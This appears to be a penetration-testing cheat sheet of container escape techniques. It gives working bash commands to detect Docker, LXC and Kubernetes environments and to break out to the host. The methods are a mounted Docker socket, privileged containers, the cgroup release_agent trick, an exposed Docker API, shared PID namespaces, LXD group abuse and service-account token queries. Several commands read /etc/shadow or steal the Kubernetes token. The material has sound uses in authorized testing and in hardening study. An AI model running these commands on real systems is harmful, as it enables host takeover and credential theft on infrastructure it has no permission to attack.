# Container Escape Techniques

## Detection

### Am I in a Container?
```bash
# Docker
cat /proc/1/cgroup 2>/dev/null | grep -i docker
ls -la /.dockerenv
cat /proc/1/environ 2>/dev/null | tr '\0' '\n' | grep -i docker

# LXC/LXD
cat /proc/1/cgroup 2>/dev/null | grep -i lxc
ls -la /dev/lxd

# Kubernetes
ls /var/run/secrets/kubernetes.io/
env | grep KUBERNETES
cat /etc/resolv.conf | grep -i cluster
```

## Docker Escapes

### Docker Socket Mounted
```bash
# Check
ls -la /var/run/docker.sock

# If accessible - escape to host
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json
curl -s --unix-socket /var/run/docker.sock \
    -X POST http://localhost/containers/create \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","HostConfig":{"Binds":["/:/host"],"Privileged":true},"Cmd":["/bin/sh"]}'
```

### Privileged Container
```bash
# Check
cat /proc/1/status | grep -i cap
# CapEff: 0000003fffffffff means privileged

# Mount host filesystem
fdisk -l
mount /dev/sda1 /mnt
cat /mnt/etc/shadow
chroot /mnt
```

### Capabilities Abuse

#### CAP_SYS_ADMIN
```bash
# If cap_sys_admin:
mount -t cgroup -o rdma cgroup /tmp/cgroup
mkdir /tmp/cgroup/escape
echo 1 > /tmp/cgroup/escape/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgroup/release_agent
echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/output" >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgroup/escape/cgroup.procs"
cat /output
```

#### CAP_DAC_READ_SEARCH
```bash
# Read any file on host
# Use shocker exploit
```

### Docker API Exposed
```bash
# Check
curl -s http://172.17.0.1:2375/version
curl -s http://host.docker.internal:2375/version

# Exploit
curl -X POST http://<API>:2375/containers/create \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","Cmd":["/bin/sh"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'
```

### Docker --pid=host
```bash
# If PID namespace shared with host
ps aux  # Shows host processes
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

## LXC/LXD Escape
```bash
# Check group membership
id | grep lxd

# If in lxd group
lxc image import ./alpine.tar.gz --alias myimage
lxc init myimage mycontainer -c security.privileged=true
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
lxc start mycontainer
lxc exec mycontainer /bin/sh
# Host filesystem at /mnt/root
```

## Kubernetes Escape
```bash
# Check service account permissions
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk https://kubernetes.default.svc/api/v1/ -H "Authorization: Bearer $TOKEN"

# List pods
curl -sk https://kubernetes.default.svc/api/v1/namespaces/default/pods -H "Authorization: Bearer $TOKEN"

# If can create pods - mount host filesystem
# Create pod with hostPath mount
```
